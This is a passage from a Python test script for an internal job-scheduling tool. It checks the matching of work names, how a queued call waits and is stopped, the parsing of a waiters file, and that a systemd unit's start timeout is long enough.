      GL.same_work(R('scoped-tl', 'a86105tls'), 'l4tlv86105 #86105 check-tests-lane|1320521') and GL.same_work(R('scoped-tl', 'a86105tls'), 'l4tlv86105-9d7ee174-x')
      and not GL.same_work(R('gated', 'gated86105'), 'l4tlv86105 #86105 check-tests-lane|1320521') and not GL.same_work(R('l1-rows', 'a86105r'), 'l4tlv86105 #86105 check-tests-lane|1'))
check('by kind: gated for gated, gfe for a Flutter row, l<N>r<digits> for own tests, the cargo-blocked gate for gcb; the same name always',
      GL.same_work(R('gated', 'gated7'), 'gated7b #7|1') and GL.same_work(R('fe-file', 'gfe7'), 'gfe7-file-aaaaaaaa-3') and GL.same_work(R('l1-rows', 'a7r'), 'l3r7 #7|9')
      and GL.same_work(R('gate-cargo-blocked', 'gcb7'), 'queue-X-gaterow.sh x cover7g1 scripts/check-cargo-blocked.sh #7 |1') and GL.same_work(R('lock-deny', 'glk7'), 'glk7 #7|1')
      and not GL.same_work(R('lock-deny', 'glk7'), 'gated7 #7|1') and not GL.same_work(R('l1-rows', 'a7r'), 'l3rx7 #7|1'))


# a call that waits in the picker's line (the observer, 9 Dec): it waits; the switch turned off stops it there; the round lock holds
_wt = tempfile.mkdtemp(prefix='gl-wait-')
_hold = os.path.join(_wt, 'hold.sh')
open(_hold, 'w').write('#!/bin/bash\nfor i in 1 2 3 4 5 6; do echo "slotdefault: slotpick HOLD (every host over rr/LOAD-HOLD); nothing queued; waiting" >&2; sleep 1; done\n'
                       'echo "slotdefault: L6_SLOT unset -> picker chose 3" >&2; echo "x-aaaaaaaa-3 DETACHED-LAUNCH rc=0 tag=x-aaaaaaaa-3"\n')
_keep_poll = GL.POLL_S
GL.POLL_S = 1
try:
    _c = {'argv': ['timeout', '60', 'bash', _hold], 'env': {'PATH': os.environ['PATH']}, 'cwd': _wt}
    _t0 = time.time(); rc, out = GL.run_call(_c)
    check('a HOLD now waits: the call stays in the line through its HOLD answers and launches when it gets a slot', rc == 0 and time.time() - _t0 >= 5 and 'DETACHED-LAUNCH rc=0' in out
          and GL.classify(rc, out, 'x', _t0)[0] == 'launched')
    _t0 = time.time(); rc, out = GL.run_call(_c, stop=lambda: time.time() - _t0 > 2)
    check('the switch turned off while the call waits in the line: it is stopped there within a poll, and that is "not-yet" (nothing queued)',
          time.time() - _t0 < 5 and GL.STOPPED_MARK in out and 'picker chose' not in out and GL.classify(rc, out, 'x', _t0)[0] == 'not-yet')
    rc, out = 0, 'slotdefault: L6_SLOT unset -> picker chose 3\n' + GL.STOPPED_MARK
    check('stopped AFTER the call had its slot: "unknown", never tried again until a person settles it', GL.classify(rc, out, 'zz-none', time.time())[0] == 'unknown')
    rc, out = 6, 'HEAD-MOVED-NOT-LAUNCHED #7001 a1a1a1a1 -> b2b2b2b2 : the change left this head while the launch waited for a slot; nothing queued'
    check('the change\'s commit moved while the call waited (lane 6\'s L6_HEADCHECK at the slot): nothing launched, and the row at the OLD commit is closed; the new commit gets its own plan',
          GL.classify(rc, out, 'zz-none', time.time())[:2] == ('skipped', 'the change left this commit while the launch waited: nothing launched'))
finally:
    GL.POLL_S = _keep_poll


# the picker's real waiter line ends the hint with "|<pid>" and no space (9 Dec: gated86099 placed beside lane 6's waiting one)
open(GL.WAITERS, 'w').write('gated86099 #86099|3651285\t2\t1796805421\t1796810536\t3651285\t1796810536\tgated86099 \n'
                            'a86099r #86099|2739931\t2\t1\t1\t2739931\t1\ta86099r #86099\n')
check('waiting_for reads the real line form: "<hint>|<pid>" with no space before the bar', len(GL.waiting_for(86099, 'f' * 40)) == 2
      and GL.waiting_for(86099, 'f' * 40)[0] == 'gated86099 #86099' and GL.waiting_for(1609, 'f' * 40) == [])
check('and same_work then finds lane 6\'s waiting gated86099 for the planned gated86099', GL.same_work({'kind': 'gated', 'name': 'gated86099'}, GL.waiting_for(86099, 'f' * 40)[0]))
open(GL.WAITERS, 'w').close()


# the unit lets a round's calls wait their full time in the picker's line (9 Dec: TimeoutStartSec=900 killed a waiting round at 15 min)
_svc = open(os.path.join(os.path.dirname(BIN), 'systemd', 'train-guest-rows.service')).read()
_m = re.search(r'^TimeoutStartSec=(\d+)$', _svc, re.M)
check('the unit\'s TimeoutStartSec covers a call\'s whole wait (CALL_TIMEOUT_S) and the planning: systemd never kills a round that is waiting in line',
      _m is not None and int(_m.group(1)) >= GL.CALL_TIMEOUT_S + 600)

print('%d failed' % bad if bad else 'all passed')
sys.exit(1 if bad else 0)
